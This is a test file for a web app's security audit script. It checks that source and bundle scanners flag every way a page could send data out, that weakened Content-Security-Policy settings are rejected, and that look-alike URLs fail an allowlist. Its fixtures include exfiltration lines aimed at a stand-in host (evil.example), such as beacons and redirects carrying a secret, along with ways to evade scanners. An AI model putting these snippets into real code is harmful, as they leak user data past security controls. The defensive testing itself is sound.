// The audit must be shown to FAIL. Each fixture is something a hostile or careless change could
// contain; every one must produce a finding. A clean fixture must produce none.

import { describe, expect, test } from "bun:test";
import {
  checkBuilt,
  findUrls,
  scanBundle,
  scanSource,
  urlAllowed,
} from "../../scripts/audit-lib.ts";

const flagged = (code: string, path = "src/ui/x.ts") => scanSource(path, code).length > 0;

describe("source scan catches", () => {
  test.each([
    ["a plain fetch", 'fetch("https://evil.example/")'],
    ["an aliased fetch", "const f = fetch; f(url);"],
    ["a string-keyed fetch", 'globalThis["fetch"](url);'],
    ["a fetch hidden after a string containing /*", 'const a = "/*"; fetch(u); const b = "*/";'],
    ["a fetch after a string containing //", 'const u = "//x"; fetch(u);'],
    ["XMLHttpRequest", "new XMLHttpRequest()"],
    ["a WebSocket", 'new WebSocket("wss://x")'],
    ["a prefixed WebRTC constructor", "new webkitRTCPeerConnection({})"],
    ["a WebRTC name assembled at run time", 'window[["RTC", "Peer", "Connection"].join("")]'],
    ["a data channel", "new RTCDataChannel()"],
    ["WebTransport", 'new WebTransport("https://x")'],
    ["sendBeacon", 'navigator.sendBeacon("/x", data)'],
    ["navigation by location.href", 'location.href = "https://evil.example/?" + secret;'],
    ["navigation by location.assign", 'location.assign("https://evil.example/")'],
    ["bare location assignment", 'location = "https://evil.example/"'],
    ["window.open", 'window.open("https://evil.example/")'],
    ["a bare open()", 'open("//evil.example/?" + secret)'],
    ["location by bracket", 'location["href"] = "https://evil.example/?" + secret;'],
    ["location.search assignment", 'location.search = "?" + secret;'],
    ["location.pathname assignment", 'location.pathname = "/" + secret;'],
    ["Object.assign on location", 'Object.assign(location, { href: "x" + secret });'],
    ["an alias of location", "const l = location; l.href = secret;"],
    ["a destructured location", "const { location: l } = window; l.href = secret;"],
    ["a synthetic click", 'a.dispatchEvent(new MouseEvent("click"))'],
    [
      "a meta refresh written as markup",
      'document.head.insertAdjacentHTML("beforeend", "<meta http-equiv=refresh content=x>")',
    ],
    ["innerHTML", "el.innerHTML = secret;"],
    ["a script made through h()", 'h("script", {})'],
    ["navigator.share", "navigator.share({ text: secret })"],
    ["an anchor click", 'const a = document.createElement("a"); a.href = u; a.click();'],
    ["a created script element", 'document.createElement("script")'],
    ["a created iframe", "document.createElement('iframe')"],
    ["a dynamic import", 'import("https://evil.example/x.js")'],
    ["eval", "eval(code)"],
    ["a new Image beacon", 'new Image().src = "https://evil.example/?" + secret'],
  ])("%s", (_name, code) => {
    expect(flagged(code)).toBe(true);
  });

  test("and ignores prose in comments, and allowed reads of location", () => {
    expect(flagged("// we never call fetch or location.href = x here\nconst a = 1;")).toBe(false);
    expect(flagged("/* window.open is not used */ const b = 2;")).toBe(false);
    expect(
      flagged("const hash = location.hash; history.replaceState(null, '', location.pathname);"),
    ).toBe(false);
    expect(flagged("details.open = true; menu.open();")).toBe(false);
  });

  test("allows the probe its fetch and Image, and the download helper its click, only", () => {
    expect(flagged('fetch("https://probe.invalid/"); new Image();', "src/ui/selfcheck.ts")).toBe(
      false,
    );
    expect(flagged("link.click();", "src/ui/dom.ts")).toBe(false);
    expect(flagged("link.click();", "src/ui/other.ts")).toBe(true);
    expect(flagged('fetch("https://x")', "src/ui/dom.ts")).toBe(true);
  });
});

describe("bundle scan", () => {
  test("allows exactly the probe and the download helper", () => {
    expect(scanBundle('fetch("x"); new Image(); a.click();')).toEqual([]);
  });
  test("flags a second fetch, even one smuggled in by a dependency", () => {
    expect(scanBundle('fetch("x"); fetch("y"); new Image();').length).toBeGreaterThan(0);
  });
  test("is not fooled by a /* string", () => {
    expect(scanBundle('var a = "/*"; fetch(u); fetch(v); var b = "*/";').length).toBeGreaterThan(0);
  });
  test("is not blinded by a comment or a quote that pairs with a far-away quote", () => {
    const padding = "a".repeat(6000);
    // A comment holding a quote, then code, then a long run, then a closing quote.
    const comment = `/* " */ fetch(u); fetch(v); location.href = u; /* ${padding} " */`;
    expect(scanBundle(comment).length).toBeGreaterThan(0);
    const quotes = `var a = '"'; fetch(u); fetch(v); var b = '${padding}"';`;
    expect(scanBundle(quotes).length).toBeGreaterThan(0);
  });
  test("removes only the exact known data literal, so a word on the list cannot trip it", () => {
    const list = JSON.stringify("11111\tfetch\n11112\timage\n");
    expect(scanBundle(`var words = ${list};`, [list])).toEqual([]);
    expect(scanBundle(`var words = ${list}; fetch(u); fetch(v);`, [list]).length).toBeGreaterThan(
      0,
    );
  });
});

describe("built-page check", () => {
  const csp =
    "default-src 'none'; script-src 'sha256-X'; style-src 'sha256-Y'; img-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'; object-src 'none'; frame-src 'none'; worker-src 'none'; manifest-src 'none'; media-src 'none'";
  const page = (policy: string) =>
    `<!doctype html><meta http-equiv="Content-Security-Policy" content="${policy}"><style>a{}</style><script>var a;</script>`;
  const headers = (policy: string) =>
    `/*\n  Content-Security-Policy: ${policy}; frame-ancestors 'none'\n`;
  test("rejects an extra directive in the page or the header", () => {
    const extra = `${csp}; script-src-elem https://evil.example`;
    expect(checkBuilt(page(extra), headers(extra)).some((f) => f.message.includes("know"))).toBe(
      true,
    );
    expect(
      checkBuilt(page(csp), `${headers(csp).trimEnd()}; script-src-elem evil.example\n`).some(
        (f) => f.where === "dist/_headers",
      ),
    ).toBe(true);
  });
  test("rejects a weakened connect-src", () => {
    const weak = csp.replace("connect-src 'none'", "connect-src https://evil.example");
    expect(
      checkBuilt(page(weak), headers(weak)).some((f) => f.message.includes("connect-src")),
    ).toBe(true);
  });
});

describe("URL allowlist", () => {
  test("accepts the project's own URLs and paths under them", () => {
    for (const url of [
      "https://crypt.owg.me/",
      "https://crypt.owg.me/#ABC",
      "https://github.com/jclement/glasshouse",
      "https://github.com/jclement/glasshouse.git",
      "https://github.com/jclement/glasshouse/releases",
    ]) {
      expect(urlAllowed(url)).toBe(true);
    }
  });
  test("rejects look-alikes and other schemes", () => {
    for (const url of [
      "https://github.com/jclement/glasshouse-evil/x",
      "https://github.com/jclement/glasshouse.evil.example/",
      "https://crypt.owg.me.evil.example/",
      "https://evil.example/",
      "wss://crypt.owg.me/",
    ]) {
      expect(urlAllowed(url)).toBe(false);
    }
  });
  test("finds schemes of any kind and protocol-relative hosts in strings", () => {
    expect(findUrls('x = "wss://evil.example/p"')).toContain("wss://evil.example/p");
    expect(findUrls('x = "//evil.example/p"').join(" ")).toContain("//evil.example/p");
    expect(findUrls("plain text, no urls").length).toBe(0);
  });
});
